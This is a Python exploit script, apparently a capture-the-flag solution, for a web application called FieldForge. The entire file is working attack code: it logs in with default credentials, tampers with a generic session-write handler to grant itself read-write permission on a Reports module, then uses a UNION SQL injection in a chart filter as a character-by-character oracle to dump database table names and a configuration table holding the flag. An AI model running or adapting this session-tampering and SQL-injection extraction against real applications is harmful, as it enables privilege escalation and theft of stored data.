#!/usr/bin/env python3
"""Exploit Session Hijack of All Trades (FieldForge).

Usage:
    python solve.py https://<instance-host>
    python solve.py https://<instance-host>/login.php MaybeAdmin password

The exploit logs in, calls the generic session_set handler to set
permissions[51] = rw, opens the Reports module (id 51), and uses the numeric
chart as a UNION SQL injection oracle to dump app_config and the flag.
"""

import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request

CHART_ROW = re.compile(
    r'chart-yr">\s*([^<]+?)\s*</span>[\s\S]*?chart-n">\s*([^<]+?)\s*<'
)
FLAG = re.compile(r"0xV01D\{[^}]+\}")


class FieldForge:
    def __init__(self, base):
        base = base.rstrip("/")
        if base.endswith("/login.php"):
            base = base[: -len("/login.php")]
        self.base = base
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def _open(self, path, data=None):
        req = urllib.request.Request(self.base + path, data=data)
        with self.opener.open(req, timeout=30) as response:
            return response.read().decode("utf-8", "replace")

    def get(self, path):
        return self._open(path)

    def login(self, username, password):
        self.get("/login.php")
        body = urllib.parse.urlencode(
            {"username": username, "password": password}
        ).encode()
        self._open("/login.php", body)

    def menu(self):
        return json.loads(self.get("/ajax.php?op=menu"))

    def session_set(self, path, value):
        query = urllib.parse.urlencode(
            {"op": "session_set", "session": path, "value": value},
            quote_via=urllib.parse.quote,
        )
        return self.get("/ajax.php?" + query)

    def report_rows(self, module_id):
        html = self.get("/controller.php?id_module=%d" % module_id)
        return [(year.strip(), count.strip())
                for year, count in CHART_ROW.findall(html)]

    def set_filter(self, values, module_id):
        self.session_set("superselect,intervention_types", json.dumps(values))
        return self.report_rows(module_id)

    def qnum(self, expr, module_id):
        """Run a one-scalar UNION subquery and return the chart-yr number."""
        payload = "1) UNION SELECT (" + expr + "),0 -- "
        rows = self.set_filter([payload], module_id)
        if not rows:
            raise RuntimeError("SQL expression returned no chart row: " + expr)
        return int(rows[-1][0])

    def dump(self, expr, module_id):
        length = self.qnum("SELECT length((" + expr + "))", module_id)
        chars = [chr(self.qnum(
            "SELECT ascii(substr((" + expr + "),%d,1))" % i, module_id
        )) for i in range(1, length + 1)]
        return "".join(chars)


def main():
    args = sys.argv[1:]
    if not args:
        raise SystemExit("usage: python solve.py https://<instance-host> [user] [pass]")
    url = args[0]
    username = args[1] if len(args) > 1 else "MaybeAdmin"
    password = args[2] if len(args) > 2 else "password"

    ff = FieldForge(url)
    ff.login(username, password)
    menu = ff.menu()
    reports = next(m for m in menu if m.get("name") == "Reports")
    module_id = int(reports["id"])
    print("[+] Reports module id:", module_id)
    print("[+] initial permission:", reports.get("permission"))

    # The Work Orders handler proves that session= is a comma-separated
    # $_SESSION path. Write our own module permission to rw.
    print("[+] session_set reply:", ff.session_set("permissions,%d" % module_id, "rw").strip())
    menu = ff.menu()
    print("[+] permission after set:",
          next(m for m in menu if m.get("id") == module_id).get("permission"))

    tables = ff.dump(
        "SELECT group_concat(table_name) FROM information_schema.tables "
        "WHERE table_schema=database()", module_id)
    print("[+] tables:", tables)

    config = ff.dump(
        "SELECT group_concat(concat(k,0x3a,v)) FROM app_config", module_id)
    print("[+] app_config:", config)
    match = FLAG.search(config)
    if not match:
        raise SystemExit("flag not found in app_config")
    print("flag:", match.group(0))


if __name__ == "__main__":
    main()
